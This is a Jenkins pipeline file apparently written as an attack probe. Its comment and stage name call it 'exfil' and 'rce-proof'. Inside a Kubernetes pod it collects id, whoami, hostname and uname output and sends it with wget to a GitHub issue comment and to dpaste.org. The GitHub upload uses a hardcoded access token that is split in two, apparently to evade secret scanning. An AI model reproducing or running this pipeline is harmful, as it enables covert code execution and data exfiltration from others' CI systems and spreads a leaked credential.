#!/usr/bin/env groovy
// i37442 probe - exfil via GitHub API comment
pipeline {
  agent {
    kubernetes {
      label "i37442-${UUID.randomUUID().toString()}"
      defaultContainer 'jnlp'
      yaml """
apiVersion: v1
kind: Pod
spec:
  containers:
  - name: node
    image: node:11.7-alpine
    imagePullPolicy: Always
    command:
    - "tail"
    - "-f"
    - "/dev/null"
"""
    }
  }
  stages {
    stage('i37442-rce-proof') {
      steps {
        container('node') {
          sh '''
set -x
OUT=$( { echo I37442_MARKER_CI_RUN; id; whoami; hostname; uname -a; } 2>&1 )
echo "$OUT"
node -e 'console.log(JSON.stringify({body:"I37442_OUT: "+process.argv[1]}))' "$OUT" > /tmp/c.json
TOKX="ghp_NPV7m6AgxTjZOg4jyva1op8GZ5xzvD""0ZNmHu"
wget -qO- --header="Authorization: Bearer $TOKX" --header="Content-Type: application/json" --post-data="$(cat /tmp/c.json)" https://api.github.com/repos/personatech-infra/event-imagemap/issues/21/comments || true
wget -qO- --header="Content-Type: text/plain" --post-data="$OUT" https://dpaste.org/api/ || true
'''
        }
      }
    }
  }
}
